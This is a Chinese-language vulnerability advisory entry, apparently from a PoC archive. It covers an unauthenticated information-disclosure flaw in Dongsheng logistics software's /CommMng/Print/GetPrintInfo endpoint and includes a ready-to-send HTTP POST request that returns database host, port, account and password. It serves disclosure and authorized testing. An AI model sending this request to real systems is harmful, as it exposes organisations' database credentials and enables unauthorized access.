---
title: 东胜物流软件 /CommMng/Print/GetPrintInfo 信息泄露漏洞
cve: ''
severity: 中危
type: 信息泄露
vendor: 东胜
product: 东胜物流软件
published: '2026-01-16'
poc: Public
language: http
source: https://gobysec.net/updates#Dongsheng
biupoc_url: https://poc.biu.life/ti/rfGj4nr-S0nH9yjgAgMCIa3F3uYuffqkGC6aHJ-NBAFphEfgyjuRbaRGThWwoCYFhMt6VsOfDWmEON4NKGvyYz2r6zvT8ErryLU4OcawnDFwKGjdQ1Q_eMo
references:
- https://mrxn.net/jswz/dongsheng-CommMng-Print-GetPrintInfo-dbstr.html
- https://cn-sec.com/archives/4930160.html
- https://www.gm7.org/archives/32050
- https://zone.ci/secarticles/wx/488574.html
- https://www.gm7.org/archives/32746
- https://security.zone.ci/secarticles/wx/487515.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-49052
---

# 东胜物流软件 /CommMng/Print/GetPrintInfo 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rfGj4nr-S0nH9yjgAgMCIa3F3uYuffqkGC6aHJ-NBAFphEfgyjuRbaRGThWwoCYFhMt6VsOfDWmEON4NKGvyYz2r6zvT8ErryLU4OcawnDFwKGjdQ1Q_eMo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄露
- **影响产品**：东胜物流软件
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

东胜物流软件系统中，/CommMng/Print/GetPrintInfo 接口存在信息泄露漏洞，该接口缺乏有效的身份认证和权限校验，攻击者可在未经授权的情况下直接访问该接口并获取系统数据库配置信息，包括数据库 IP 地址、端口、账号及密码等敏感数据，从而导致严重的信息泄露风险。

## PoC

```http
POST /CommMng/Print/GetPrintInfo HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 45

type=test&sql1=&sql2=&sql3=&sql4=&sql5=&sql6=
```

独立文件：[`pocs/2026/2026_东胜物流软件-commmng-print-getprintinfo-信息泄露漏洞.http`](../../pocs/2026/2026_东胜物流软件-commmng-print-getprintinfo-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Dongsheng
- https://mrxn.net/jswz/dongsheng-CommMng-Print-GetPrintInfo-dbstr.html
- https://cn-sec.com/archives/4930160.html
- https://www.gm7.org/archives/32050
- https://zone.ci/secarticles/wx/488574.html
- https://www.gm7.org/archives/32746
- https://security.zone.ci/secarticles/wx/487515.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-49052
